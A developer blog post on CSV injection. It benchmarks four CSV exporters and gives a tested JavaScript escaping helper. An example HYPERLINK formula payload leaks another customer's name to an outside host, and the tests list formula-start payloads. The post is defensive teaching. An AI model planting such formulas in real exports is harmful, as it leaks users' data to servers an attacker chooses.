---
title: Your CSV export is an attack surface
description: A cell that starts with = can run as a formula when someone opens your export. One shared helper with tests keeps it text without breaking negative numbers.
date: 2026-12-26T20:30:00+05:30
tags: [security, csv, testing]
cases: [csv-export-main-thread, xss-innerhtml-trap, prompt-injection-ui-input]
---

{% casey "tldr" %}Anything a user typed can end up in a CSV that someone else opens in a spreadsheet, and a cell that starts with `=`, `+`, `-` or `@` can run as a formula there. Put every cell in double quotes, double the quotes inside, and put a single quote in front of text that starts like a formula, but not in front of a real negative number. Do it in one helper with tests, and send every export through it.{% endcasey %}

Most apps with a table have an "Export CSV" button. The data in that table often comes from people outside your team: customer names, delivery notes, ticket titles. The person who clicks export is usually inside your team, and the first thing they do with the file is open it in a spreadsheet.

That makes the export a channel from your users to your staff's spreadsheet program. Spreadsheets don't treat a cell as plain text if it looks like a formula.

I built a small sample with six orders and four ways to export them, then read each file back with [SheetJS](https://sheetjs.com/), a JavaScript spreadsheet library, the way a spreadsheet would open it.

## How a name becomes a formula

Say a customer sets their name to this:

```text
=HYPERLINK("https://example.com/?c="&B2,"Refund status")
```

In a spreadsheet, that cell is a link that reads "Refund status". The address it opens ends with whatever is in cell B2, which in an orders export is another customer's name. Someone on your support team clicks it, and that name goes to a server the customer chose.

The [OWASP page on CSV injection](https://owasp.org/www-community/attacks/CSV_Injection) lists the characters that start this: `=`, `+`, `-`, `@`, a tab, a carriage return and a line feed at the start of a cell, and in some locales the full-width forms `＝ ＋ － ＠` too.

When SheetJS read a CSV cell that said `"=1+1"`, it came back as a formula, not text. SheetJS only does that for `=`; for the other characters, OWASP is the source for how spreadsheet programs behave.

## Four exporters

These are four exporters you'll find in real codebases, from the quickest to the one I'd ship:

| Exporter | What it does |
|---|---|
| Join with commas | `row.join(',')` for each row |
| Quote when needed | Puts a field in double quotes when it has a comma, a quote or a line break, and doubles the quotes inside |
| Quote every formula start | The same, plus a `'` before any value that starts with `=`, `+`, `-` or `@` |
| Shared helper | Every field in double quotes, a `'` before text that starts like a formula unless it is a plain number, and an empty cell for a missing number |

The six orders are made up to hit every problem at once: a comma in a name ("Lee, Sam"), quotes and a line break in notes, the `HYPERLINK` name above with a refund of -42.5, a note with a semicolon in it, and one order with no amount yet.

## Join with commas breaks the file before anyone attacks it

`row.join(',')` doesn't know that a name can contain a comma. "Lee, Sam" became two cells, and the note with a line break in it became two rows. SheetJS read 7 rows from a file with 6 orders, and only 1 of the 6 orders came back with all four values where they belong. Only 1 of the 5 amounts landed in the amount column.

[RFC 4180](https://www.rfc-editor.org/rfc/rfc4180), the closest thing CSV has to a spec (it calls itself informational, not a standard), covers this: a field with a comma, a double quote or a line break goes in double quotes, and a double quote inside it is written twice. That's what "quote when needed" does, and it fixed the structure: 6 rows, all 5 amounts in place.

It didn't fix the formula. The `HYPERLINK` name has commas in it, so it was quoted, but quoting doesn't change what the cell holds. SheetJS still read it as a formula.

## Quote formula starts, but not negative numbers

The OWASP advice is to put a single quote in front of a cell that starts like a formula, so the spreadsheet reads it as text. "Quote every formula start" does that for every value, and the formula was gone, but the refund went with it. Its amount is -42.5, which starts with `-`, so it was written as `'-42.5`. A spreadsheet can't add up text, so the refund drops out of every total. SheetJS did something stranger: it read `'-42.5` as the date 5/1/42.

{% casey "gotcha" %}OWASP lists `-` as a formula start and says nothing about negative numbers. Follow the list to the letter and every refund, credit and loss in your exports turns into text. The fix is to skip the quote when the whole value is a plain number, which can't do anything as a formula.{% endcasey %}

A plain number here is an optional minus, digits, and an optional decimal part. `-42.5` and `-42.50` pass. `-1+1` doesn't, and neither does anything longer that starts with a minus.

## Semicolons

Spreadsheets don't all split a CSV on commas. Depending on the region they're set up for, some split on semicolons, and OWASP names both separators. Opened that way, a comma-separated file is a mess anyway, but nothing in it should run.

I read every file again with SheetJS set to split on semicolons. The note `Call first;=HYPERLINK("https://example.com","Track order")` split at the semicolon, and the second half started with `=`. All three of the first exporters ended up with a formula.

"Quote when needed" and "quote every formula start" both put that note in quotes, so why did it split? Because the line starts with the order number, which they write bare. To a reader splitting on semicolons, that line is one long field that starts with `10415`, so the quote marks after it are just characters, and the semicolon inside them still splits. When every field is in quotes, numbers included, the line opens with a quote and the semicolon stays inside it. The shared helper's file came back with no formula.

Quoting a number doesn't make it text, either. SheetJS read `"-42.5"` back as the number -42.5, and the shared helper's file had all 5 amounts right.

## The shared helper

Here is the whole thing:

```js
const FORMULA_START = /^[=+\-@\t\r\n\uFF1D\uFF0B\uFF0D\uFF20]/;
const PLAIN_NUMBER = /^-?\d+(\.\d+)?$/;

export function csvCell(value) {
  if (value == null) return '';
  if (typeof value === 'number') return Number.isFinite(value) ? `"${value}"` : '';
  let text = String(value);
  if (FORMULA_START.test(text) && !PLAIN_NUMBER.test(text)) text = `'${text}`;
  return `"${text.replaceAll('"', '""')}"`;
}

export function toCsv(rows) {
  return rows.map((row) => row.map(csvCell).join(',')).join('\r\n');
}
```

A missing number becomes an empty cell. That's the related bug I'd fix in the same pass: an exporter that writes `Number(amount) || 0` turns "not paid yet" into a real-looking 0, and a report that shows $0.00 for it is wrong in a way nobody questions. `NaN` and `Infinity` get the same treatment.

The quote in front of a name costs something: SheetJS keeps it as part of the text, so a phone number written as +44 shows up with an apostrophe. I'd take that over a formula. OWASP also warns that no escaping is safe for every program that might read the file.

{% casey "tip" %}One helper only helps if every export uses it. Put a line in your security guide or contributing notes ("every CSV goes through `csvCell`"), and give each export a test that feeds it a row of payloads. A new export written with `join(',')` then fails a test instead of a review.{% endcasey %}

The tests are short, and `node:test` is enough:

```js
test('text that starts like a formula gets a quote in front', () => {
  for (const v of ['=1+1', '+1+1', '-1+1', '@SUM(1,1)', '\t=1+1', '＝1+1']) {
    assert.equal(csvCell(v), `"'${v}"`);
  }
});

test('negative numbers stay numbers', () => {
  assert.equal(csvCell(-42.5), '"-42.5"');
  assert.equal(csvCell('-42.50'), '"-42.50"');
});

test('a missing number is an empty cell, not 0', () => {
  for (const v of [null, undefined, NaN, Infinity]) assert.equal(csvCell(v), '');
});
```

## Excel files

An .xlsx file stores a type with every cell, so a string can stay a string whatever it starts with. Whether it does depends on the library writing it.

I wrote the same six orders with two JavaScript libraries and counted formula cells in the saved sheet. SheetJS 0.18.5 (`aoa_to_sheet`) and ExcelJS 4.4.0 (`addRow`) both saved 0: the `HYPERLINK` name went in as text.

openpyxl 3.1.5, a common Python library for the same job, decides by the first character. A value that starts with `=` was saved as a formula, `HYPERLINK` included. Setting `cell.data_type = 's'` after assigning the value saved it as text. If your backend builds the spreadsheet, check how it decides, with a test like the ones above.

## The results

Each file was read back with SheetJS, splitting on commas and then on semicolons. There are 6 orders and 5 amounts.

| Exporter | Rows read | Amounts right | Orders intact | Formulas, comma / semicolon |
|---|---|---|---|---|
| Join with commas | 7 | 1 | 1 | 1 / 1 |
| Quote when needed | 6 | 5 | 5 | 1 / 1 |
| Quote every formula start | 6 | 4 | 5 | 0 / 1 |
| Shared helper | 6 | 5 | 6 | 0 / 0 |

## How to test it

Download the [whole sample](/writing/csv-export/sample.zip), then run `npm install`, `npm test` and `npm run check`. The check writes the four files to `out/` so you can open them yourself, prints every count as JSON and fails if the shared helper's file opens with a formula, a missing order or a wrong amount. Its row from the run above:

```json
"shared helper": {
  "rows": 6,
  "formulas": 0,
  "amountsCorrect": 5,
  "ordersIntact": 6,
  "formulasWithSemicolons": 0
}
```
